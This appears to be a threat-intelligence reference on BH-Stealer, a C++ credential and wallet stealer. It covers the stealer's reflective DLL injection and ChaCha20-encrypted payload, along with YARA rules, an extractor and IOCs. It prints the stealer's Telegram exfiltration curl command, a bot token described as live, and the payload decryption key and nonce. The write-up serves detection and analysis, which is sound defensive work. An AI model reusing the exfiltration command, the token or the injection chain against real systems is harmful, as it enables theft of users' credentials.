# BH-Stealer — family reference

BH-Stealer is a **native x64 C++ (MSVC vc143, C++17/std::filesystem)
credential + wallet stealer with Telegram exfil** — no builder, no panel:
buyers edit `BHStealer.cpp` compile-time `#define CHAT_ID` / `#define
BOT_TOKEN` and recompile in VS2022. Its distinguishing technique is a
**direct-syscall Reflective DLL Injection** (`NtAllocateVirtualMemory` /
`NtWriteVirtualMemory` / `NtCreateThreadEx` via `syscalls.cpp`) of a
**ChaCha20-encrypted payload** (RCDATA resource `PAYLOAD_DLL`, file
`chrome_decrypt.enc`, 1 419 264 B) into headless Chrome/Edge/Brave, where
the injected DLL dumps the `logins` SQLite table in-browser and returns
results over a named pipe (`\\.\pipe\ChromeDecryptIPC_`). Exfiltration is a
runtime-assembled `curl -F … https://api.telegram.org/bot<TOKEN>/
sendDocument` call. The kit ships **no final exe** (objs + PDB + the
encrypted payload only). The KillStealers extractor recovers the TG
token/chat id from `.rdata`, walks the RCDATA resource tree, and
ChaCha20-decrypts the real payload to a valid PE.

## 1. Family overview

* **Name:** BH-Stealer (README: "BH-Stealer Is Powerfull stealer made in
  C++" — no version, no credits).
* **Language / runtime:** native x64 C++ (MSVC vc143; VS project
  `BHStealer.vcxproj`, x64 Release). No packer.
* **Components:** stub only — no builder, no panel. Buyers recompile with
  their own `#define`s.
* **Config:** compile-time `#define`s (Telegram chat id + bot token);
  browser/steal feature set is **hardcoded** (wallets map, extension map,
  services list — not runtime-configurable).
* **Toolchain quirks:** `libs/chacha/chacha20.h` referenced but **not
  shipped** in the corpus.

Components (corpus `work/x/source-codes/bh-stealer-main-zip/BH-Stealer-main/`):

| Role | Path | Size | sha256 |
|---|---|---|---|
| Main stealer source | `BHStealer/BHStealer.cpp` | 31 954 | `157d537fd729648aa8c87e5375711cd2ca6f73380e540ac89e9f7c75ad662a35` |
| Injector source | `BHStealer/Injector.cpp` | 34 045 | `54d416ca9d12b1a468d2cc4086d6569585cff6e0d6dfa7cbef9fb105afa50022` |
| Header | `BHStealer/Functions.h` | 94 | `37747747d28f7452f0df501fcddcd47810c00264c2b3c8d71ae1b90728e3a400` |
| Direct syscalls | `BHStealer/syscalls.cpp` / `syscalls.h` | 3 688 / 1 060 | `045b33c5…bb83c7bc` / `d4e1a076…eb489695` |
| Resource script | `BHStealer/resource.rc` (`PAYLOAD_DLL RCDATA "chrome_decrypt.enc"`) | 40 | `57271298…ce8e0c8` |
| Encrypted payload | `BHStealer/chrome_decrypt.enc` | 1 419 264 | `252fb240726d9590e55402cebbb19417b9085f08fc24c3846fc4d088e79c9da9` |
| Compiled objects | `BHStealer/x64/Release/BHStealer.obj` / `Injector.obj` / `resource.res` | — | `abba3739…05b1031` / `2c04a19a…ddc6aa` / `588b5b81…9b7770f` |
| PDB | `x64/Release/BHStealer.pdb` | 3 149 824 | `6306ad6c62244e1dc5f347cdb40111549315eb43b394da4ace0851331419a1c7` |

**No final `BHStealer.exe` in the corpus** — the build dir has objs/tlog/pdb;
build logs (`BHStealer.tlog/*`) confirm the MSBuild link of `BHStealer.exe`
at `x64\Release\`, so the artifact name is proven even though the exe was
stripped from the repo. The `.obj` files are the shipped-artifact
equivalents used for anchor verification.

## 2. Kit provenance

Ultimate-Stealer-Collection batch: a single source ZIP
(`bh-stealer-main-zip/BH-Stealer-main/`, GitHub-mirror layout) with full
C++ sources, VS project, build outputs (objs, tlog, PDB) and the encrypted
chrome-decryption payload. README is one line of bravado with no
version/credits. No kit-authored YARA/writeup/extractor existed — all
deliverables re-derived by fresh static analysis, including a **real
decrypt** of the 1.4 MB payload with a pure-Python ChaCha20
(`work/analysis/_w3d/bh_chacha_verify.py`). TLP:AMBER per the suite
header.

## 3. Technical analysis

### Config storage — compile-time `#define`s

```cpp
#define CHAT_ID   "6560547276"                       // BHStealer.cpp:19
#define BOT_TOKEN "7443616110:AAFQrILmHSfiXb-Xvi49lUv-dm54cC78NlA"  // :20
```

In a shipped exe both land as **plain ASCII strings in `.rdata`**
(verified: both appear in the real compiled `BHStealer.obj`). The exfil
command is assembled at runtime (`BHStealer.cpp:746-749`):

```
curl -F "chat_id=..." -F "document=@%TEMP%\%USERNAME%_BHStealer.zip"
     -F "caption=User: ... | Folders: ..." https://api.telegram.org/bot<TOKEN>/sendDocument
```

### Crypto — ChaCha20 payload (verified decrypt)

**ChaCha20 (RFC 7539: 96-bit nonce, 32-bit counter starting 0)**
decrypting the RCDATA payload — key material (`Injector.cpp:33-41`):

```
key   = 1b 27 55 64 73 8b 9f 4d 58 4a 7d 67 8c 79 77 46
        be 6b 4e 0c 54 57 cd 95 18 de 7e 21 47 66 7c 94
nonce = 4a 51 78 62 8d 2d 4a 54 88 e5 3c 50
```

Verified decrypt (pure-Python ChaCha20, `bh_chacha_verify.py`): the real
1 419 264-byte `chrome_decrypt.enc` decrypts to `4d5a9000 03000000 …` —
a **valid PE** (MZ, `PE\0\0` @ 0x118, x64 `0x20b`, 6 sections:
.text/.rdata/.data/.pdata/.fptable/.reloc), saved as
`_w3d/bh_chrome_decrypt.dll`. The decrypted DLL contains
statically-linked sqlite3 (`SELECT origin_url, username_value,
password_value FROM logins;`), `Local State` master-key handling, and the
pipe sentinel `__DLL_PIPE_COMPLETION_SIGNAL__`. Browser credential
decryption inside the payload is the standard DPAPI + AES-GCM v10 path —
no kit keys beyond the ChaCha pair. **No config encryption**: TG
token/chat id are plaintext.

### Injection chain (behavior)

Direct syscalls (`NtAllocateVirtualMemory`, `NtWriteVirtualMemory`,
`NtCreateThreadEx`) → Reflective DLL Injection of the decrypted payload
into a headless Chrome/Edge/Brave launched with
`--disable-software-rasterizer --no-sandbox` (`Injector.cpp:371`) →
in-browser SQLite `logins` extraction → results returned over named pipe
`\\.\pipe\ChromeDecryptIPC_` → zipped (`%TEMP%\<user>_BHStealer.zip`,
staging `%LOCALAPPDATA%\BHStealer`) → `curl` upload to Telegram.

## 4. YARA suite — `rules/bhstealer_suite.yar`

Two rules (v1.0, 2026-12-15, TLP:AMBER), both PE-guarded:

| Rule | Weight | Anchors | Condition |
|---|---|---|---|
| `BhStealer_Suite` | 3 | `$a1 "7443616110:AAFQrILmHSfiXb-Xvi49lUv-dm54cC78NlA"` (default token), `$a2 "ChromeDecryptIPC_"` (wide), `$a3 "PAYLOAD_DLL"` (wide) | any of 3 |
| `BhStealer_Suite_Support` | 1 | ChaCha key hex `{1b 27 55 … 7c 94}`, `__DLL_PIPE_COMPLETION_SIGNAL__`, `_BHStealer.zip` (wide), `chrome_decrypt.enc`, `ReflectiveLoader`, `6560547276` | 2 of 6 |

Anchor table (from `work/analysis/bh-stealer/anchors.json`):

| Anchor | Context | Weight | Exclusivity |
|---|---|---|---|
| `7443616110:AAFQrILmHSfiXb-Xvi49lUv-dm54cC78NlA` | BOT_TOKEN `#define`, in compiled `BHStealer.obj` | 3 | unique — **live TG token, IOC + anchor** (rotates per operator) |
| `ChromeDecryptIPC_` | pipe prefix (wide, `Injector.obj`) | 3 | unique |
| `PAYLOAD_DLL` | RCDATA resource name (wide) | 3 | unique |
| `1b 27 55 64 73 8b 9f 4d 58 4a 7d 67 8c …` | `g_decryptionKey[32]`, `Injector.cpp:33` | 1 | **demoted — cross-fires in the FP matrix** |
| `__DLL_PIPE_COMPLETION_SIGNAL__` | pipe sentinel (obj/pdb/DLL) | 2 | **demoted — cross-fires** |
| `_BHStealer.zip` | exfil zip name (wide) | 2 | unique |
| `chrome_decrypt.enc` | payload filename (`resource.rc`) | 2 | unique |
| `ReflectiveLoader` | RDI export lookup | 1 | generic RDI term — support only |
| `6560547276` | CHAT_ID `#define` | 1 | numeric — use only next to token |

**Lineage notes (cross-family demotions):** `work/demotion_log.json`
records **six demoted BH anchors** — the wide prefixes `/\x00/\x00C\x00O\x00N\x00F\x00I\x00G\x0`
(wide `//CONFIG`), `P\x00A\x00Y\x00L\x00O\x00A\x00D\x00_\x0` (wide
`PAYLOAD_`), `B\x00l\x00i\x00t\x00z\x00e\x00d\x00C\x0` (wide `BlitzedC`),
the ChaCha key hex `1B 27 55 64 73 8B 9F 4D 58 4A 7D 67 8C`,
`ReflectiveLoader`, and `__DLL_PIPE_COMPLETION_SIGNAL__`. Motivation, per
the v0.3 FP matrix: both `BhStealer_Suite` and `BhStealer_Suite_Support`
fire on the **Blitzed-13 corpus** (4 files: `lib/Blitzed Grabber.exe`,
`blitzed grabber.exe.bak`, `sexx.exe`, `testtt.exe`) and on **Raven
v1.3** (`Raven Stealer v1.3.exe`) — a native-kit wide-string overlap
(PAYLOAD/pipe-sentinel naming conventions are shared across these
corpora). Those cross-family fires are recorded, not silenced: the exact
demotions removed the prefix-generic anchors, and the durable identifiers
are the exact strings `ChromeDecryptIPC_` / `PAYLOAD_DLL` / the default
token. Generic terms (`ReflectiveLoader`, `api.telegram.org`,
`--no-sandbox`) are deliberately never identifying.

## 5. Extractor — `toolsrc/bhstealerextractor`

KillStealers extractor contract: `argv[1]` = sample path; `[BHStealer]`
progress lines; `BHStealer_extractor_output.json` in the CWD announced via
`KSEXTRACT:JSONFILE:<path>`; exit 0 = ran to completion (even when
`identified:false`), non-zero only for operational failures. The kit-default
ChaCha20 key/nonce are embedded as documented constants.

Identification gates / legs:

1. **Native PE:** family anchors (TG token literal, `ChromeDecryptIPC_`
   wide, `PAYLOAD_DLL` wide, default ChaCha key bytes) → TG token regex
   `[0-9]{8,10}:[A-Za-z0-9_-]{30,}` over `.rdata` ASCII + adjacent chat
   id; **RCDATA `PAYLOAD_DLL` walk → ChaCha20 decrypt → inner PE verify**
   (sqlite logins-dump + pipe-signal components emitted).
2. **COFF object files** (`BHStealer.obj` / `Injector.obj`): the same
   anchor scan over the obj's ASCII+wide strings.
3. **Kit source text:** `BHStealer.cpp` `#define` parse; `Injector.cpp`
   key/nonce parse; `resource.rc` / README legs.

Implementation note (from the validation record): a **local RFC-7539
ChaCha20 implementation** is used because `grabberkit.ChaCha20Crypt` has an
unexercised key-loop bug (reads 12 words from a 32-byte key); the shared
helper was left untouched and the local implementation used instead.
Static parsing only; never executed; no network; no writes outside the CWD
JSON.

JSON output shape: shared `grabberkit.Report` — `tool, version,
input{path,size,sha256}, family, identified, components[] (compiled_object
/ stub_source / injector_source / resource_script), config{bot_token,
chat_id, chacha_key_hex, chacha_nonce_hex}, iocs{telegram_tokens,
telegram_chats, gates, other}, artifacts[], notes`.

## 6. IOCs

| IOC | Kind | Source |
|---|---|---|
| `7443616110:AAFQrILmHSfiXb-Xvi49lUv-dm54cC78NlA` | **live Telegram bot token** (kit default config; present in compiled `BHStealer.obj`) | `BHStealer.cpp:20` |
| `6560547276` | Telegram chat id | `BHStealer.cpp:19` |
| `https://api.telegram.org/bot<token>/sendDocument` | exfil endpoint | `BHStealer.cpp:746-749` |
| `%TEMP%\<username>_BHStealer.zip` | exfil artifact name | `BHStealer.cpp` |
| `%LOCALAPPDATA%\BHStealer` | staging dir | source |
| `\\.\pipe\ChromeDecryptIPC_` | injector↔payload named pipe | `Injector.cpp` |
| `chrome_decrypt.enc` / `PAYLOAD_DLL` | kit resource artifacts | `resource.rc` |
| ChaCha key `1b275564738b9f4d584a7d678c797746be6b4e0c5457cd9518de7e2147667c94`, nonce `4a5178628d2d4a5488e53c50` | payload crypto constants | `Injector.cpp:33-41` |

Per-build operator-controlled values (do not block-list blanks): the two
`#define`s (`BOT_TOKEN`, `CHAT_ID`) — everything else is hardcoded.

## 7. Validation record

From `work/validations/bh-stealer.json` (target
`work/x/source-codes/bh-stealer-main-zip/BH-Stealer-main/BHStealer/x64/Release/BHStealer.obj`):

* **Result:** exit 0, `identified: true`; config keys recovered:
  `bot_token`, `chat_id`, `kit_default_config`, `chacha_key_hex`,
  `chacha_nonce_hex`; IOC set = the live token, chat, exfil endpoint +
  artifacts.
* **Shipped-artifact legs:** real `BHStealer.obj` (bigobj COFF) →
  `compiled_object` with BOT_TOKEN + CHAT_ID from the object's string
  table (score 5); `Injector.obj` → `compiled_object`
  (`ChromeDecryptIPC_`/`PAYLOAD_DLL` wide, score 8); `BHStealer.cpp` →
  `stub_source` (`#define` parse + 5 IOCs); `Injector.cpp` →
  `injector_source` (ChaCha key/nonce hex parsed); `resource.rc` →
  `resource_script`.
* **Full native-exe vector:** validated on the synthetic x64 PE fixture in
  `work/fix/bh-stealer` whose RCDATA `PAYLOAD_DLL` embeds the **real**
  1 419 264-byte `chrome_decrypt.enc`: extractor identifies (score 18),
  extracts token+chat from `.rdata`, walks the resource tree, and
  ChaCha20-decrypts the real blob to a valid MZ/PE with the sqlite
  logins-dump + pipe-signal components emitted.
* `go build` + `go vet` clean (`built: true`).
* The analysis-side decrypt verification (`bh_chacha_verify.py`) backstops
  the constants.

## 8. Limitations & known gaps

1. **No final exe in the corpus** — exe-level layout (exact `.rsrc`
   offsets of `PAYLOAD_DLL`, `.rdata` offsets of the token) is inferred
   from objs/PDB and validated on a synthetic fixture, not measured on a
   shipped PE.
2. **The ChaCha key is not byte-searchable in the provided obj set**
   (probably emitted as code immediates or split sections); it is proven
   correct by successful decryption — a build that rotates it (buyers
   recompile) would lose that support anchor but keep the exact-string
   identifiers.
3. **`libs/chacha/chacha20.h` missing from the corpus** — counter
   semantics were assumed RFC 7539 and validated by decryption (the
   assumption holds).
4. **Operator-rotated tokens:** the weight-3 token anchor is the *kit
   default*; every real campaign build recompiles with a fresh token, so
   durable identification rests on `ChromeDecryptIPC_` + `PAYLOAD_DLL`.
5. **Cross-family overlap with Blitzed-13 / Raven corpora** is recorded
   in the FP matrix (see §4) — triage of those samples should consult the
   Blitzed/Raven suites first (their own suites also fire there).
